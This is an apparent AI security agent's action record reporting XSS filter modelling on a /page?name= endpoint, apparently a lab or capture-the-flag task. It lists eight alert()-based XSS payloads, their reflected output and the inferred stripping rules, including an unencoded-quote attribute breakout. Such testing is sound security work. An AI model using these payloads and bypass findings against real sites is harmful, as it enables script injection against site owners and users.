# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## XSS关键字过滤规则建模结果（Task 1-3-2）\n\n### 过滤规则总结\n\n通过对 /page?name= 端点发送 8 种经典 XSS payload 并分析反射片段，确认以下服务端过滤规则：\n\n| # | Payload | 反射结果 | 过滤判定 |\n|---|---------|----------|----------|\n| 1 | `\u003cscript\u003ealert('XSS')\u003c/script\u003e` | `cript\u003ealert()script\u003e` | `\u003cs` 被剥离；`'XSS'` 被删除；`\u003c/s` 被剥离 |\n| 2 | `\u003cimg src=x onerror=alert('XSS')\u003e` | `mg src=x onerror=alert()\u003e` | `\u003ci` 被剥离；`'XSS'` 被删除 |\n| 3 | `\u003csvg onload=alert('XSS')\u003e` | `vg onload=alert()\u003e` | `\u003cs` 被剥离；`'XSS'` 被删除 |\n| 4 | `\u003cbody onload=alert('XSS')\u003e` | `ody onload=alert()\u003e` | `\u003cb` 被剥离；`'XSS'` 被删除 |\n| 5 | `javascript:alert('XSS')` | `javascript:alert()` | `'XSS'` 被删除；协议字符串保留 |\n| 6 | `\u003ca href='javascript:alert(\"XSS\")'\u003eXSS\u003c/a\u003e` | ` href='javascript:alert()'\u003eXSSa\u003e` | `\u003ca` 被剥离；`\"XSS\"` 被删除；`\u003c/a` 被剥离；标签外裸 `XSS` 保留 |\n| 7 | `\u003ciframe src=javascript:alert('XSS')\u003e` | `frame src=javascript:alert()\u003e` | `\u003ci` 被剥离；`'XSS'` 被删除 |\n| 8 | `\"-alert(1)-\"` | `value=\"\"-alert(1)-\"\"\u003e` | 双引号未编码，属性提前闭合 |","identifier":"xss_filter_modeling_evidence","next_movements":[{"content":"XSS关键字过滤探测 - 完成过滤规则建模","id":"xss_keyword_filter_probe","op":"doing"}]}
```

